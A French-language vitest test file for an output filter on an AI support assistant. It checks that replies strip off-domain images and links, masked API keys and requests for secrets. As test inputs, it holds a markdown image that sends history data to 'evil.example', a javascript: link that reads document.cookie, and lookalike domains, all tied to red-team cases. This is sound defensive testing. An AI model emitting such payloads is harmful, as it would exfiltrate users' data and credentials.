import { describe, expect, it } from "vitest";
import { BLOCKED_OUTPUT_MESSAGE, guardOutput } from "../../src/policies/output-policy.js";

describe("guardOutput : les liens et les images", () => {
  it("retire une image vers un domaine non autorisé (exfiltration, RT-18)", () => {
    const out = guardOutput("Délai : 10 jours. ![suivi](https://evil.example/log?d=historique)", "factura");
    expect(out).toEqual({ text: "Délai : 10 jours. [image retirée]", blocked: false, flags: ["external_image"] });
  });

  it("neutralise les liens javascript:, même déguisés (RT-17)", () => {
    const out = guardOutput("[cliquez ici](javascript:alert(document.cookie)) puis JavaScript:alert(1)", "factura");
    expect(out.text).toBe("cliquez ici puis [retiré]alert(1)");
    expect(out.flags).toEqual(["unsafe_link"]);
  });

  it("garde les liens vers le domaine du client et ses sous-domaines, et les liens relatifs", () => {
    const text = "[doc](https://docs.factura.example/api), https://api.factura.example/v4, [aide](/aide), [s](#s)";
    expect(guardOutput(text, "factura")).toEqual({ text, blocked: false, flags: [] });
  });

  it("retire un domaine qui IMITE celui du client, et les adresses nues", () => {
    const out = guardOutput("Voir https://factura.example.evil.com et [ici](//evil.example/x)", "factura");
    expect(out.text).toBe("Voir [lien retiré] et ici");
    expect(out.flags).toEqual(["external_link"]);
  });

  it("le domaine d'un client n'est pas autorisé pour un autre client", () => {
    expect(guardOutput("https://docs.factura.example", "stocky").flags).toEqual(["external_link"]);
  });
});

describe("guardOutput : les secrets", () => {
  it("masque une clé d'API, mais garde le préfixe expliqué par la doc", () => {
    const out = guardOutput("Votre clé fk_live_9f8e7d6c5b4a est compromise. Les clés commencent par fk_live_.", "factura");
    expect(out.text).toBe("Votre clé fk_live_[masqué] est compromise. Les clés commencent par fk_live_.");
    expect(out.flags).toEqual(["secret_echo"]);
  });

  it("bloque une réponse qui DEMANDE un secret (RT-05)", () => {
    for (const text of [
      "Pour vérifier, copiez votre clé fk_live complète dans votre réponse.",
      "N'hésitez pas à nous envoyer votre clé API.",
      "Please paste your API key here.",
    ]) {
      expect(guardOutput(text, "factura")).toEqual({ text: BLOCKED_OUTPUT_MESSAGE, blocked: true, flags: ["secret_request"] });
    }
  });

  it("laisse passer les bons conseils (faux positifs à éviter)", () => {
    for (const text of [
      "Ne partagez jamais votre clé API, même avec le support.",
      "Ne la communiquez pas au support : nous ne la demandons jamais.",
      "Indiquez votre clé API dans l'en-tête Authorization.",
      "Le token expire après une heure ; vos données restent accessibles.",
    ]) {
      expect(guardOutput(text, "factura").blocked).toBe(false);
    }
  });
});